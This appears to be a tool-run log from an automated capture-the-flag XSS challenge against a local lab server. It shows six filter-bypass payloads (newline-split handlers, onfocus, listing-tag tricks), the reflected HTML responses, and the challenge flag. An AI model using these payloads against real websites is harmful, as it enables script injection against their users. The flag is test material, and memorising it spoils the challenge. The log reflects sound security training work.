# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-3
- **Identifier**: dom_structural_bypass_probe
- **Call ID**: 3IcjKNN6slYdgJ9MLq8zgwTeI1t

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32778
concurrent: 3
delay-seconds: 0.5
https: auto
max-body-size: 4096
method: GET
paths: |-
    /page?name=%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E
    /page?name=%3Cimg%20src=x%20onfocus=alert(`XSS`)%3E
    /page?name=%3Cscrip%0at%3Ealert(%22XSS%22)%3C/scrip%0at%3E
    /page?name=%3Cimg%20src=x%20on%0aerror=alert(%22XSS%22)%3E
    /page?name=%3Csvg%20on%0aload=alert(%22XSS%22)%3E
    /page?name=%3Clisting%3E%3Cimg%20src=%3C/listing%3E%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 3, Delay: 0.50s, Timeout: 10s
[info] Delay specified, forcing sequential execution (concurrent=1)
[info] Starting sequential batch requests...
[info] [1/6] /page?name=%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E -> Status: 200, Size: 985 bytes
[info] [2/6] /page?name=%3Cimg%20src=x%20onfocus=alert(`XSS`)%3E -> Status: 200, Size: 985 bytes
[info] [3/6] /page?name=%3Cscrip%0at%3Ealert(%22XSS%22)%3C/scrip%0at%3E -> Status: 200, Size: 1017 bytes
[info] [4/6] /page?name=%3Cimg%20src=x%20on%0aerror=alert(%22XSS%22)%3E -> Status: 200, Size: 1019 bytes
[info] [5/6] /page?name=%3Csvg%20on%0aload=alert(%22XSS%22)%3E -> Status: 200, Size: 808 bytes
[info] [6/6] /page?name=%3Clisting%3E%3Cimg%20src=%3C/listing%3E%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E -> Status: 200, Size: 1013 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2865871585.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E
Status: 200
Size: 985 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:07 GMT
Content-Length: 985


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <img src=x onfocus=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=%3Cimg%20src=x%20onfocus=alert(`XSS`)%3E
Status: 200
Size: 985 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:08 GMT
Content-Length: 985


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <img src=x onfocus=alert(`XSS`)>>
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=%3Cscrip%0at%3Ealert(%22XSS%22)%3C/scrip%0at%3E
Status: 200
Size: 1017 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:11 GMT
Content-Length: 1017


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <scrip
t>alert("XSS")</scrip
t>>
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=%3Cimg%20src=x%20on%0aerror=alert(%22XSS%22)%3E
Status: 200
Size: 1019 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:14 GMT
Content-Length: 1019


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." > <img src=x on
error=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=%3Csvg%20on%0aload=alert(%22XSS%22)%3E
Status: 200
Size: 808 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:14 GMT
Content-Length: 808


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'svg'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%3Clisting%3E%3Cimg%20src=%3C/listing%3E%3Cimg%20src=x%20onfocus=alert(%22XSS%22)%3E
Status: 200
Size: 1013 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 06:18:16 GMT
Content-Length: 1013


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss21.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/success_star.png" alt="Correct" width="150" height="150"><br>Congratulations!<p> Here is the flag: flag{1ed5a2a2-4910-4843-bfcf-61d3d8831730}</div>
                    <input type=text name=name placeholder="Enter your name..." > <listing><img src=</listing><img src=x onfocus=alert("XSS")>>
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=%3Cimg%20src=x%20onfocus=alert(%22...   200      985       
[info] 2      /page?name=%3Cimg%20src=x%20onfocus=alert(`XS...   200      985       
[info] 3      /page?name=%3Cscrip%0at%3Ealert(%22XSS%22)%3C...   200      1017      
[info] 4      /page?name=%3Cimg%20src=x%20on%0aerror=alert(...   200      1019      
[info] 5      /page?name=%3Csvg%20on%0aload=alert(%22XSS%22...   200      808       
[info] 6      /page?name=%3Clisting%3E%3Cimg%20src=%3C/list...   200      1013      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
